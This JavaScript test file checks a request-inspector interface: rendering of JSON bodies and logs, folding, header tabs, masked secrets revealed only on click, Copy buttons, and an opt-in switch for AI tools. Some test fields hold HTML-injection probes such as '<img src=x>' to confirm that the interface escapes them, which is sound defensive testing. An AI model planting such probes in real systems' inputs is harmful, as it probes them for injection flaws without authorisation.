  sent: side({ kind: "JSON", body: json, note: "", size: "1.2 KB", headers: [{ name: "Cookie", value: "a=[hidden]; b=[hidden]" }, { name: "Accept", value: "*/*" }], secrets: [{ n: 0, name: "password", header: -1, nth: 0 }, { n: 1, name: "a", header: 0, nth: 0 }, { n: 2, name: "b", header: 0, nth: 1 }] }),
  came: side({ kind: "Form", body: "user = <b>x</b>\nb = 2", note: "Only the first 128 KB are shown.", size: "200 KB" }),
});

async function withOne(one = withBodies()) {
  const p = await opened(views());
  p.gives.requests = () => listens([one]);
  p.gives["requests/one"] = () => one;
  p.answers["requests/value"] = () => ({ value: "geheim" });
  await p.to("to-requests");
  p.row("requests", 0).onclick();
  await p.settle();
  return p;
}

test("both bodies are there at once, with their lines, colors and parts to fold", async () => {
  const p = await withOne(), [out, back] = sides(p);
  assert.deepEqual(numbers(out), ['1▾{', '2  "name": "Ali \\"x\\" <img src=x>",', '3  "password": "[hidden]",', '4▾  "list": [', "5    1,", "6    true", "7  ],", '8  "text": "a [hidden] b"', "9}"]);
  assert.equal(out.querySelectorAll("img").length, 0, "a body is never HTML");
  assert.deepEqual(back.querySelectorAll("b").length, 0);
  const looks = (what) => out.querySelectorAll("." + what).map((e) => e.textContent);
  assert.deepEqual(looks("key"), ['"name"', '"password"', '"list"', '"text"']);
  assert.deepEqual([looks("string")[0], looks("digits"), looks("word")], ['"Ali \\"x\\" <img src=x>"', ["1"], ["true"]]);
  assert.match(out.textContent, /JSON · 1.2 KB/);
  assert.match(back.textContent, /Only the first 128 KB are shown/);

  const [first, list] = out.querySelectorAll("button").filter((b) => b.className === "fold");
  assert.deepEqual([first.tabIndex, list.tabIndex, list.values["aria-expanded"], list.values["aria-label"]], [0, -1, "true", "Lines 4 to 7"]);
  first.onkeydown({ key: "ArrowDown", preventDefault() {} });
  assert.equal(p.document.activeElement, list);
  list.onclick();
  assert.deepEqual(numbers(out).slice(3), ['4▸  "list": [ … ],', '8  "text": "a [hidden] b"', "9}"]);
  first.onclick();
  assert.deepEqual(numbers(out), ["1▸{ … }"]);
  first.onclick();
  assert.equal(numbers(out).length, 6, "the part inside is still closed");
});

test("the headers are one click away, and each side has its Copy", async () => {
  const p = await withOne();
  let [out] = sides(p);
  await p.click("Copy", out);
  const tab = (says) => out.querySelectorAll("button").find((b) => b.textContent === says);
  assert.equal(tab("Body").values["aria-selected"], "true");
  tab("Body").onkeydown({ key: "ArrowRight", preventDefault() {} });
  assert.equal(p.document.activeElement.textContent, "Headers (2)");
  assert.deepEqual(out.querySelectorAll("dd").map((d) => d.textContent), ["a=[hidden]; b=[hidden]", "*/*"]);
  await p.click("Copy", out);
  await p.click("Copy as curl");
  assert.match(p.$("requests-details").textContent, /It doesn't work as it is/);
  await p.click("Explain the error");
  assert.deepEqual(p.asked, ["requests/copy?id=7&part=sent", "requests/copy?id=7&part=sent-headers", "requests/curl?id=7", "requests/explain?id=7"]);
  assert.deepEqual(visible(p), ["errors"]);
});

test("a hidden value only comes after a click on it, and goes away again", async () => {
  const p = await withOne();
  const values = () => sides(p)[0].querySelectorAll(".value");
  assert.deepEqual(p.pasted, []);
  assert.equal(values().length, 1, "the one in a text has no button");
  assert.match(sides(p)[0].textContent, /can't show a \[hidden\] without a frame/);
  const b = values()[0], show = async () => { b.onclick(); await p.settle(); };
  assert.equal(b.values["aria-label"], "Show the value of password");
  await show();
  assert.deepEqual(p.pasted, [["requests/value?id=7&n=0", ""]]);
  assert.deepEqual([b.textContent, b.className], ["geheim", "value shown"]);
  b.onclick();
  assert.deepEqual([b.textContent, b.className], ["[hidden]", "value"], "another click hides it");
  await show();
  p.later();
  assert.equal(b.textContent, "[hidden]", "and half a minute");
  let stopped = 0;
  b.oncontextmenu({ preventDefault: () => stopped++ });
  await p.settle();
  assert.deepEqual([b.textContent, stopped], ["geheim", 1], "the right mouse button works too");
  p.listen.blur();
  assert.equal(b.textContent, "[hidden]", "another window is in front");
  await show();
  await p.to("to-home");
  assert.equal(b.textContent, "[hidden]", "another page");
  await p.to("to-requests");
  const again = values()[0];
  again.onclick();
  await p.settle();
  p.gives.requests = () => choosing();
  await p.click("Stop");
  assert.equal(again.textContent, "[hidden]");
  assert.ok(!p.$("requests").textContent.includes("geheim"));
});

test("a large body waits for a click", async () => {
  const one = withBodies();
  one.sent.body = "[\n" + "  1,\n".repeat(5000) + "  2\n]";
  const p = await withOne(one), [out] = sides(p);
  assert.equal(numbers(out).length, 300);
  await p.click("Show all 5,003 lines");
  assert.equal(numbers(out).length, 5003);
  assert.ok(!p.button("Show all 5,003 lines"));
});

test("a request that isn't there any more says so", async () => {
  const p = await withOne({ ...withBodies(), says: "This request isn't there any more.", title: "" });
  assert.equal(p.$("requests-details").textContent, "This request isn't there any more.");
});

const inLog = (p) => p.$("requests-details").querySelector(".logged");
const logs = (more) => ({ state: "lines", says: "", notes: [], files: [{ name: "app.log", text: "one <b>x</b>\npassword=[hidden]", known: "" }], ...more });

test("somebody chooses the folder of the log once, and the request shows its lines", async () => {
  const one = whole(sent(7));
  let folder = "", asked = 0;
  const p = await opened(views());
  p.gives.requests = () => listens([one], { folder });
  p.gives["requests/one"] = () => (asked++, one);
  await p.to("to-requests");
  p.row("requests", 0).onclick();
  await p.settle();
  assert.match(inLog(p).textContent, /^What the log saysChoose the folderChoose it once\./);
  assert.ok(!p.button("Another folder") && !p.button("Forget it"));
  await p.click("Choose the folder");
  assert.deepEqual(p.asked, ["requests/folder"], "the page says no path");
  folder = "shop";
  one.log = logs({ state: "none", says: "From the next one on.", files: [] });
  await p.later();
  await p.settle();
  assert.match(inLog(p).textContent, /From the next one on/, "it asks again when the folder is there");
  const before = asked;
  await p.later();
  await p.settle();
  assert.equal(asked, before);
  await p.click("Another folder");
  await p.click("Forget it");
  assert.deepEqual(p.asked.slice(1), ["requests/folder", "requests/forget"]);
});

test("the lines of the log have numbers, a Copy and the known error, and no button shows a secret", async () => {
  const p = await withOne({ ...withBodies(), log: logs({ state: "waits", says: "It reads.", files: [] }) });
  assert.match(inLog(p).textContent, /It reads/);
  p.gives["requests/one"] = () => ({ ...withBodies(), log: logs({ notes: ["These lines can also belong to another request."], files: [
    { name: "app.log", text: "one <b>x</b>\npassword=[hidden]", known: "A known error" }, { name: "logs/sql.log", text: "two", known: "Another error" }] }) });
  await p.later(); // it asks until the lines are there
  await p.settle();
  assert.deepEqual(numbers(inLog(p)), ["1one <b>x</b>", "2password=[hidden]"]);
  assert.equal(inLog(p).querySelectorAll("b").length, 0, "a log is never HTML");
  assert.equal(inLog(p).querySelectorAll(".value").length, 0);
  assert.match(inLog(p).textContent, /These lines can also belong to another request/);
  assert.doesNotMatch(inLog(p).textContent, /handbook knows/, "the answer has the same error, and it is above");
  await p.click("Copy", inLog(p));
  const [first] = inLog(p).querySelectorAll("button").filter((b) => b.values.role === "tab");
  first.onkeydown({ key: "ArrowRight", preventDefault() {} });
  assert.equal(p.document.activeElement.textContent, "logs/sql.log");
  assert.deepEqual(numbers(inLog(p)), ["1two"]);
  assert.match(inLog(p).textContent, /The handbook knows an error in these lines: Another error/);
  await p.click("Explain the error", inLog(p));
  assert.deepEqual(p.asked, ["requests/copy?id=7&part=log-0", "requests/explain?id=7&log=1"]);
  assert.deepEqual(visible(p), ["errors"]);
});

test("a known error in the log is above too, if the answer doesn't have one", async () => {
  const one = { ...withBodies(), known: "", log: logs({ files: [{ name: "a.log", text: "x", known: "" }, { name: "b.log", text: "y", known: "An error" }] }) };
  const p = await withOne(one);
  const [why] = p.$("requests-details").querySelectorAll(".why");
  assert.match(why.textContent, /The handbook knows an error in the log: An errorExplain the error$/);
  await p.click("b.log");
  assert.equal(p.$("requests-details").querySelectorAll(".why").length, 1, "only once");
  await p.click("Explain the error");
  assert.deepEqual(p.asked, ["requests/explain?id=7&log=1"]);
});

test("the AI tools see the requests only after somebody turned the switch on", async () => {
  const p = await opened(views());
  let ai = { on: false, says: "" };
  p.gives.requests = () => listens([sent(1)], { ai });
  await p.to("to-requests");
  const box = p.$("requests-ai"), says = () => p.$("requests-ai-says").textContent;
  assert.deepEqual([box.checked, p.asked], [false, []]);
  assert.match(says(), /can send what it sees to its maker/);
  ai = { on: true, says: "No AI tool has looked yet." };
  box.checked = true;
  await box.onchange({ target: box });
  await p.settle();
  assert.deepEqual([box.checked, p.asked], [true, ["requests/ai?on=true"]]);
  assert.match(says(), /^No AI tool has looked yet\. Hidden values stay hidden for it/);
  ai = { on: false, says: "" }; // it didn't work, or somebody stopped
  await p.later();
  await p.settle();
  assert.equal(box.checked, false);
});
